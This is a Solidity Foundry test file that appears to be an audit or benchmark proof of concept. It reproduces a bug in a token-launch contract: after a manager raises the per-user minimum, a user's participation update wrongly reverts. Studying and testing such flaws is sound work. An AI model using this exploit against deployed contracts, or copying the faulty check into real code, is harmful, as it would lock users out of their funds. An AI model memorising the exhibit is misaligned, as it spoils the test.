// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_191_L07_r1 is ExhibitHarness {
    bytes32 constant USER1_ID = bytes32(uint256(1));
    bytes32 constant USER2_ID = bytes32(uint256(2));
    bytes32 constant PART1 = keccak256("part1");
    bytes32 constant PART2 = keccak256("part2");
    bytes32 constant PART1_NEW = keccak256("part1new");
    bytes32 constant PART2_NEW = keccak256("part2new");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupGroup();
        _participate(user1, USER1_ID, PART1, 50 * 10 ** launch.tokenDecimals());
        _participate(user2, USER2_ID, PART2, 50 * 10 ** launch.tokenDecimals());

        UpdateParticipationRequest memory req1 = _updateReq(
            user1, USER1_ID, PART1, PART1_NEW, 48 * 10 ** launch.tokenDecimals()
        );
        bytes memory sig1 = _signRequest(abi.encode(req1));
        vm.prank(user1);
        bool okBefore = _probe(
            "updateParticipation",
            address(launch),
            abi.encodeCall(Launch.updateParticipation, (req1, sig1))
        );
        assertTrue(okBefore, "before probe should succeed");

        _attacker(manager);
        _raiseMin(45 * 10 ** launch.tokenDecimals());

        UpdateParticipationRequest memory req2 = _updateReq(
            user2, USER2_ID, PART2, PART2_NEW, 45 * 10 ** launch.tokenDecimals()
        );
        bytes memory sig2 = _signRequest(abi.encode(req2));
        vm.prank(user2);
        bool okAfter = _probe(
            "updateParticipation",
            address(launch),
            abi.encodeCall(Launch.updateParticipation, (req2, sig2))
        );
        assertFalse(okAfter, "after probe should revert due to buggy min check");
    }

    function _setupGroup() private {
        CurrencyConfig memory cfg =
            CurrencyConfig({tokenPriceBps: 2 * 10 ** currency.decimals(), isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 40 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(testLaunchGroupId, address(currency), cfg, settings);
    }

    function _participate(address user, bytes32 userId, bytes32 partId, uint256 tokenAmount) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: partId,
            userId: userId,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        uint256 currAmount = _getCurrencyAmount(testLaunchGroupId, address(currency), tokenAmount);
        vm.startPrank(user);
        currency.approve(address(launch), currAmount);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _updateReq(address user, bytes32 userId, bytes32 prevId, bytes32 newId, uint256 tokenAmount)
        private
        view
        returns (UpdateParticipationRequest memory)
    {
        return UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: userId,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
    }

    function _raiseMin(uint256 newMin) private {
        LaunchGroupSettings memory settings = launch.getLaunchGroupSettings(testLaunchGroupId);
        settings.minTokenAmountPerUser = newMin;
        vm.prank(manager);
        launch.setLaunchGroupSettings(testLaunchGroupId, settings);
    }
}
